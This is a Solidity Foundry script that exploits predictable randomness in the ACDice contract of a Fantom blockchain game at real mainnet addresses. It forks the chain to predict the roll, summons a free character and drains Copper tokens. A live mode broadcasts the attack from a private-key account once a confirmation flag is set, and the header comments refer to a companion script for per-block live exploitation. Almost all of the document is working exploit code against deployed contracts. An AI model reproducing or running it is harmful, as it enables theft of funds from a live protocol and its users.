// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function envUint(string calldata name) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function load(address target, bytes32 slot) external view returns (bytes32);
}

interface IRarity {
    function summon(uint256 _class) external payable;
    function next_summoner() external view returns (uint256);
    function ownerOf(uint256 tokenId) external view returns (address);
}
interface IACDice {
    function roll(uint8 roleIndex, uint tokenId, uint expect, uint amount) external returns (uint random, bool result);
    function copper() external view returns (address);
    function NPC() external view returns (uint);
    function NPCRole() external view returns (uint8);
    function base() external view returns (uint);
}
interface IAssetBoxX {
    function getbalance(uint8 roleIndex, uint tokenId) external view returns (uint);
    function getRole(uint8 index) external view returns (address);
}
interface IMeatNPCX {
    function claim(uint8 roleIndex, uint tokenId, uint amount) external;
}

/// @notice EX-317 Monster Gameverse ACDice predictable-roll + revert-on-loss runner.
/// Dry-run (default): forks Fantom at FORK_BLOCK (default 124558580, a live-state block where random=0) and
/// proves free Rarity summon + max 933,886 Copper drain + Meat conversion; NO broadcast.
/// Live: ACDice._isContract(msg.sender) blocks contracts, so the tx MUST be sent from an EOA.
/// Use attack_eoa.py for the timing-correct per-block live loop; this Foundry script supports a fixed
/// PHASE=summon or PHASE=roll with EXPECT supplied (computed for the next block) and broadcasts from the
/// PRIVATE_KEY EOA only when CONFIRM_BROADCAST=YES.
contract Ex317Attack {
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address private constant RARITY = 0xce761D788DF608BD21bdd59d6f4B54b2e27F25Bb;
    address private constant ACDICE = 0xf2B9729d9a8D833bEF161D3550EFEFD496f256E2;
    address private constant ACDICE_IMPL = 0x16F6f373BaE5945F7c1796Ba24Cf29dDF6c89EB1;
    address private constant COPPER = 0x53d55024E171d4e80a319e237DBfd26041B86873;
    address private constant MEAT = 0x9F0D3E73f3b5265ea8c1DB7F2D59883062d463ad;
    address private constant MEAT_NPC = 0x9C5FC9e2016bFFA00DcE7F40eB0aa475238A39Ce;
    uint256 private constant PIN = 124558580;

    bytes32 private constant H_ACDICE = 0xfc1ea81db44e2de921b958dc92da921a18968ff3f3465bd475fb86dd1af03986;
    bytes32 private constant H_IMPL = 0x662bf571b4b3397794bcc69b0f1cee052cd45479863e1e4d243deec2509eeab5;
    bytes32 private constant H_COPPER = 0x3fb7647d0012721d4ea505cb0cd2d5912d6940c60ce4062577f3b0c578c156d0;
    bytes32 private constant H_RARITY = 0x56979723eddbfd046ef3183dfdd7180284065b785192ae5e445dc7afc96133ae;

    event Preflight(string key, uint256 value);
    event Result(uint256 random, bool win, uint gain);

    function _checkCode() internal view {
        require(ACDICE.code.length > 0 && keccak256(ACDICE.code) == H_ACDICE, "ACDice proxy codehash changed");
        require(ACDICE_IMPL.code.length > 0 && keccak256(ACDICE_IMPL.code) == H_IMPL, "ACDice impl codehash changed");
        require(COPPER.code.length > 0 && keccak256(COPPER.code) == H_COPPER, "Copper AssetBox codehash changed");
        require(RARITY.code.length > 0 && keccak256(RARITY.code) == H_RARITY, "Rarity codehash changed");
    }

    function run() external {
        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string("NO"));
        bool live = keccak256(bytes(confirm)) == keccak256(bytes("YES"));
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "RPC_URL empty");

        if (!live) {
            uint256 forkBlock = vm.envOr("FORK_BLOCK", PIN);
            vm.createSelectFork(rpc, forkBlock);
            require(block.chainid == 250, "wrong chain");
            _checkCode();
            address attacker = address(0xA11CE);
            vm.deal(attacker, 10 ether);
            uint256 npcBefore = IAssetBoxX(COPPER).getbalance(3, 0);
            uint256 flag = uint256(vm.load(ACDICE, bytes32(uint256(0))));
            uint256 rand = uint256(keccak256(abi.encodePacked(uint256(blockhash(block.number - 1)), flag + 1))) % 100;
            require(rand <= 94, "pick a winnable FORK_BLOCK (or use attack_eoa.py loop)");
            uint256 expect = rand < 3 ? 3 : rand + 1;
            uint256 amount = vm.envOr("AMOUNT", uint256(32768));
            require(amount > 0 && amount % 1024 == 0 && amount <= 32768, "amount illegal");
            uint256 odds = 98 * 10000 / expect - 10000;
            uint256 winAmt = odds * amount / 10000;
            uint256 gain = winAmt - (winAmt * 10 / 100);
            emit Preflight("fork_block", block.number);
            emit Preflight("random", rand);
            emit Preflight("expect", expect);
            emit Preflight("npc_before", npcBefore);
            emit Preflight("expected_gain", gain);
            uint256 nextBefore = IRarity(RARITY).next_summoner();
            vm.prank(attacker);
            IRarity(RARITY).summon(1);
            uint256 tokenId = nextBefore;
            require(IRarity(RARITY).ownerOf(tokenId) == attacker, "summon failed");
            vm.prank(attacker);
            (uint256 random, bool win) = IACDice(ACDICE).roll(1, tokenId, expect, amount);
            uint256 gainActual = IAssetBoxX(COPPER).getbalance(1, tokenId);
            uint256 npcAfter = IAssetBoxX(COPPER).getbalance(3, 0);
            emit Result(random, win, gainActual);
            emit Preflight("npc_after", npcAfter);
            require(win && gainActual == gain && npcBefore - npcAfter == gain, "unexpected result");
            // Show Meat conversion is one-way and costs 12 Copper per 1 Meat
            vm.prank(attacker);
            IMeatNPCX(MEAT_NPC).claim(1, tokenId, 100);
            emit Preflight("meat_minted_for_1200_copper", IAssetBoxX(MEAT).getbalance(1, tokenId));
            emit Preflight("copper_after_meat", IAssetBoxX(COPPER).getbalance(1, tokenId));
        } else {
            require(keccak256(bytes(confirm)) == keccak256(bytes("YES")), "CONFIRM_BROADCAST=YES required");
            uint256 pk = vm.envUint("PRIVATE_KEY");
            vm.startBroadcast(pk);
            _checkCode();
            string memory phase = vm.envOr("PHASE", string("summon"));
            if (keccak256(bytes(phase)) == keccak256(bytes("summon"))) {
                uint256 nextBefore = IRarity(RARITY).next_summoner();
                IRarity(RARITY).summon(1);
                emit Preflight("tokenId", nextBefore);
            } else if (keccak256(bytes(phase)) == keccak256(bytes("roll"))) {
                uint256 tokenId = vm.envUint("TOKEN_ID");
                uint256 expect = vm.envUint("EXPECT");
                uint256 amount = vm.envOr("AMOUNT", uint256(32768));
                require(expect >= 3 && expect <= 95, "expect out of range");
                require(amount > 0 && amount % 1024 == 0 && amount <= 32768, "amount illegal");
                (uint256 random, bool win) = IACDice(ACDICE).roll(1, tokenId, expect, amount);
                uint256 bal = IAssetBoxX(COPPER).getbalance(1, tokenId);
                emit Result(random, win, bal);
            } else {
                revert("PHASE must be summon or roll");
            }
            vm.stopBroadcast();
        }
    }
}
